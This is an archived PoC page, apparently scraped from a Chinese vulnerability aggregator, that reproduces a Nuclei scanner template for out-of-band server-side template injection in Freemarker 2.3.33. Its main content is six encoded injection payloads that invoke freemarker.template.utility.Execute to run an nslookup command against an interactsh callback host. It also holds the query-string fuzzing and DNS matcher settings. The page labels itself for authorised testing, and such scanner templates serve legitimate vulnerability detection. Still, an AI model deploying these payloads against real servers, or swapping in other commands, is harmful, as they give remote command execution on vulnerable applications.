---
title: 'freemarker-oob: Freemarker 2.3.33 - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Freemarker 2.3.33
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/freemarker-oob.yaml
biupoc_url: https://poc.biu.life/ti/ecNg-VxURkIj-AnzftukKpxWkv0_UOxbtGekt3HT_41Q4nVNa_fiextQ2oczccd7h3aucB8MrrfPswMUaYD9oqsbL96t1lCAWwDkteRBmVC-Ow
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-java-freemarker
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://www.synack.com/exploits-explained/exploits-explained-discovering-a-server-side-template-injection-vuln-in-freemarker/
- https://freemarker.apache.org/docs/versions_2_3_33.html
- https://pentest-tools.com/vulnerabilities-exploits/freemarker-2330-sandbox-bypass-server-side-template-injection_26564
---

# freemarker-oob: Freemarker 2.3.33 - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ecNg-VxURkIj-AnzftukKpxWkv0_UOxbtGekt3HT_41Q4nVNa_fiextQ2oczccd7h3aucB8MrrfPswMUaYD9oqsbL96t1lCAWwDkteRBmVC-Ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Freemarker 2.3.33
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: freemarker-oob

info:
  name: Freemarker 2.3.33 - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK,ritikchaddha
  severity: high
  reference:
    - https://mvnrepository.com/artifact/org.freemarker/freemarker
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#freemarker---code-execution
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "%3c%23assign%20rce%3d%22freemarker.template.utility.Execute%22%3fnew()%3e%20%0d%0a%24%7b%20rce(%22nslookup%20-type=SRV%20{{interactsh-url}}%22)%20%7d"
        - "%3c%23assign%20rce%3d%22freemarker.template.utility.Execute%22%3fnew()%3e%20%0d%0a%24%7b%20rce(%22nslookup%20-type=SRV%20{{interactsh-url}}%22)%20%7d"
        - "[#assign%20ex%20=%20%27freemarker.template.utility.Execute%27?new()]${%20ex(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22)}"
        - "${%22freemarker.template.utility.Execute%22?new()(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22)}"
        - "#{%22freemarker.template.utility.Execute%22?new()(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22)}"
        - "[=%22freemarker.template.utility.Execute%22?new()(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22)]"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a0047304502202b533c2fc497cb5f4aea5ee153daddc845b4842f7d720cce22180dbed1d863930221009f66d4268153e923175756d1f615947f9da0febc97d2d1ebfdba84b6d3644866:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_freemarker-oob-freemarker-2-3-33-out-of-band-template-injection.yaml`](../../pocs/2025/2025_freemarker-oob-freemarker-2-3-33-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/freemarker-oob.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-java-freemarker
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://www.synack.com/exploits-explained/exploits-explained-discovering-a-server-side-template-injection-vuln-in-freemarker/
- https://freemarker.apache.org/docs/versions_2_3_33.html
- https://pentest-tools.com/vulnerabilities-exploits/freemarker-2330-sandbox-bypass-server-side-template-injection_26564
